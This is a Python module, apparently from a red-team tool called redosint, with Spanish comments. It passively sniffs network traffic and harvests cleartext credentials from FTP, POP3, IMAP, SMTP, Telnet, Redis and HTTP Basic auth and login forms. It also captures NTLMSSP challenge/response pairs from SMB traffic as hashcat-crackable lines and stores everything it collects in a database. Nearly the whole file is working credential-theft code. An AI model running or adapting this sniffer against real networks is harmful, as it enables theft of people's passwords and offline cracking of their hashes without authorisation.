# Archivo: creds.py
# Ruta: redosint/modules/creds.py
import base64
import logging
import re
import time
from urllib.parse import unquote_plus

from scapy.all import AsyncSniffer, Raw
from scapy.layers.inet import IP, TCP

from .. import crypto, db, ntlm
from ..util import ts

log = logging.getLogger("redosint.creds")

PORTS = {21: "ftp", 23: "telnet", 25: "smtp", 110: "pop3", 143: "imap",
         6379: "redis", 1883: "mqtt", 80: "http", 8080: "http"}

FILTER = "tcp and (" + " or ".join(f"port {p}" for p in PORTS) + " or port 445)"

SMB_PORT = 445
SMB_TTL = 30.0
SMB_BUF = 262144


def _save(c, proto, host, user, pw, conf=60, pcap_file=None, frame_no=None):
    """Upsert atomico por huella. Primera evidencia gana; hits suma."""
    user = "" if user is None else str(user)
    pw = "" if pw is None else str(pw)
    now = ts()
    fingerprint = crypto.fp(proto, host, user, pw)
    row = c.execute("""
        INSERT INTO creds(source,proto,host,username,password,ts,confidence,
                          fp,hits,first_ts,last_ts,pcap_file,frame_no,key_id)
        VALUES(?,?,?,?,?,?,?,?,1,?,?,?,?,?)
        ON CONFLICT(fp) DO UPDATE SET
            hits=creds.hits+1,
            last_ts=excluded.last_ts,
            confidence=MAX(creds.confidence, excluded.confidence),
            pcap_file=COALESCE(creds.pcap_file, excluded.pcap_file),
            frame_no=COALESCE(creds.frame_no, excluded.frame_no)
    """, ("wire", proto, host, crypto.enc(user), crypto.enc(pw), now, conf,
          fingerprint, now, now, pcap_file, frame_no, crypto.key_id()))
    row = c.execute("SELECT id FROM creds WHERE fp=?", (fingerprint,)).fetchone()
    db.finding_once(c, "high", f"Credencial en claro ({proto})",
                    f"{host} usuario={user} (cred #{row['id']}, ver tabla creds)")
    c.commit()


def _save_hash(c, host, info, challenge, pcap_file=None, frame_no=None):
    """Upsert NTLM por (host,user,domain).

    La respuesta NTLM cambia en cada auth, asi que la identidad no incluye el
    hash. hashval/challenge son last-wins (solo la ultima es crackeable);
    pcap_file/frame_no son first-wins (evidencia de la primera captura).
    """
    user = info.get("user") or ""
    domain = info.get("domain") or ""
    nt = info.get("nt") or b""
    line = ntlm.hashcat_line(user, domain, challenge, nt)
    fingerprint = crypto.fp("smb", host, user.lower(), domain.lower())
    now = ts()
    row = c.execute("""
        INSERT INTO creds(source,proto,host,hash_type,hashval,nt_user,nt_domain,
                          challenge,nt_response,fp,key_id,hits,first_ts,last_ts,ts,
                          confidence,pcap_file,frame_no)
        VALUES('wire','smb',?,'ntlmssp',?,?,?,?,?,?,?,1,?,?,?,80,?,?)
        ON CONFLICT(fp) DO UPDATE SET
            hits=creds.hits+1,
            last_ts=excluded.last_ts,
            hashval=COALESCE(excluded.hashval, creds.hashval),
            challenge=COALESCE(excluded.challenge, creds.challenge),
            nt_user=excluded.nt_user,
            nt_domain=excluded.nt_domain,
            nt_response=COALESCE(excluded.nt_response, creds.nt_response),
            pcap_file=COALESCE(creds.pcap_file, excluded.pcap_file),
            frame_no=COALESCE(creds.frame_no, excluded.frame_no),
            key_id=excluded.key_id
    """, (host, crypto.enc(line) if line else None, crypto.enc(user), crypto.enc(domain),
          challenge.hex() if challenge else None,
          crypto.enc(nt.hex()) if nt else None,
          fingerprint, crypto.key_id(), now, now, now, pcap_file, frame_no))
    row = c.execute("SELECT id FROM creds WHERE fp=?", (fingerprint,)).fetchone()
    db.finding_once(c, "high", "Hash NTLMSSP capturado",
                    f"{host} {user} (cred #{row['id']}, reutilizable)")
    c.commit()


def _handle_smb(c, ip, data, dport, state, challenges, pcap_file=None, frame_no=None):
    """Correlaciona Type 2 (challenge) y Type 3 (response) por par de IPs."""
    if dport == SMB_PORT:
        client, server = ip.src, ip.dst
    else:
        client, server = ip.dst, ip.src

    key = (client, server, SMB_PORT)
    buf = state.get(key, b"") + data
    state[key] = buf[-SMB_BUF:]
    info = ntlm.parse_ntlmssp(buf)
    if not info:
        return
    state[key] = b""

    now = time.monotonic()
    for old_key in [k for k, (_, exp) in challenges.items() if exp < now]:
        challenges.pop(old_key, None)

    if info["type"] == ntlm.TYPE2:
        challenges[(client, server)] = (info["challenge"], now + SMB_TTL)
    elif info["type"] == ntlm.TYPE3:
        hit = challenges.get((client, server))
        challenge = hit[0] if hit and hit[1] >= now else None
        _save_hash(c, server, info, challenge, pcap_file, frame_no)


def _http(c, host, data, pcap_file=None, frame_no=None):
    m = re.search(rb"Authorization:\s*Basic\s+([A-Za-z0-9+/=]+)", data, re.I)
    if m:
        try:
            raw = base64.b64decode(m.group(1)).decode("utf-8", "replace")
            u, _, p = raw.partition(":")
            _save(c, "http-basic", host, u, p, 90, pcap_file, frame_no)
        except Exception:
            log.debug("basic auth ilegible", exc_info=True)

    body = data.split(b"\r\n\r\n", 1)[-1].decode("utf-8", "replace")
    user_re = re.compile(r"(?:^|[&?])(?:user|username|login|email)=([^&\s]+)", re.I)
    pass_re = re.compile(r"(?:^|[&?])(?:pass|password|passwd|pwd)=([^&\s]+)", re.I)
    gu = user_re.search(body)
    gp = pass_re.search(body)
    if gu and gp:
        _save(c, "http-form", host, unquote_plus(gu.group(1)),
              unquote_plus(gp.group(1)), 70, pcap_file, frame_no)


def handle(c, pkt, state, challenges, sink=None):
    """Escribe el frame antes de parsear: la evidencia existe aunque no haya creds."""
    pcap_file = frame_no = None
    if sink is not None:
        pcap_file, frame_no = sink.write(pkt)
    try:
        if not pkt.haslayer(TCP) or not pkt.haslayer(Raw) or not pkt.haslayer(IP):
            return
        ip, tcp = pkt[IP], pkt[TCP]
        data = bytes(pkt[Raw])
        dport, sport = int(tcp.dport), int(tcp.sport)

        if dport in PORTS:
            port, server = dport, ip.dst
        elif sport in PORTS:
            port, server = sport, ip.src
        elif SMB_PORT in (dport, sport):
            _handle_smb(c, ip, data, dport, state, challenges, pcap_file, frame_no)
            return
        else:
            return

        key = (ip.src, ip.dst, port)
        buf = state.get(key, b"") + data
        state[key] = buf[-8192:]
        if len(state) > 4096:
            state.clear()
        txt = buf.decode("latin-1", "replace")
        proto = PORTS[port]

        if proto in ("ftp", "pop3"):
            u = re.search(r"USER (\S+)", txt)
            p = re.search(r"PASS (\S+)", txt)
            if u and p:
                _save(c, proto, server, u.group(1), p.group(1), 60, pcap_file, frame_no)
        elif proto == "imap":
            m = re.search(r"LOGIN\s+(\S+)\s+(\S+)", txt, re.I)
            if m:
                _save(c, proto, server, m.group(1).strip('"'), m.group(2).strip('"'),
                      60, pcap_file, frame_no)
        elif proto == "smtp":
            m = re.search(r"AUTH PLAIN\s+([A-Za-z0-9+/=]+)", txt)
            if m:
                try:
                    parts = base64.b64decode(m.group(1) + "===").split(b"\x00")
                    if len(parts) >= 3:
                        _save(c, proto, server, parts[1].decode(errors="replace"),
                              parts[2].decode(errors="replace"), 70,
                              pcap_file, frame_no)
                except Exception:
                    log.debug("AUTH PLAIN ilegible", exc_info=True)
            if "AUTH LOGIN" in txt.upper():
                m = re.search(r"([A-Za-z0-9+/=]{4,})\r?\n([A-Za-z0-9+/=]{4,})", txt)
                if m:
                    try:
                        u = base64.b64decode(m.group(1) + "===").decode(errors="replace")
                        p = base64.b64decode(m.group(2) + "===").decode(errors="replace")
                        _save(c, proto, server, u, p, 50, pcap_file, frame_no)
                    except Exception:
                        log.debug("AUTH LOGIN ilegible", exc_info=True)
        elif proto == "telnet":
            u = re.search(r"(?:login|usuario)[:\s]+(\S+)", txt, re.I)
            p = re.search(r"Password[:\s]+(\S+)", txt, re.I)
            if u and p:
                _save(c, proto, server, u.group(1), p.group(1), 40, pcap_file, frame_no)
        elif proto == "redis":
            m = re.search(r"AUTH\s+(\S+)", txt)
            if m:
                _save(c, proto, server, "default", m.group(1), 60, pcap_file, frame_no)
        elif proto == "http":
            _http(c, server, buf, pcap_file, frame_no)
    except Exception:
        log.debug("paquete de credenciales descartado", exc_info=True)


def start(cfg, stop, sink=None):
    c = db.conn(cfg.db, "creds")
    state = {}
    challenges = {}
    sniffer = AsyncSniffer(iface=cfg.iface,
                           prn=lambda pkt: handle(c, pkt, state, challenges, sink),
                           store=0, filter=FILTER)
    sniffer.start()
    print(f"[creds] escucha de protocolos en claro en {cfg.iface}")
    return sniffer
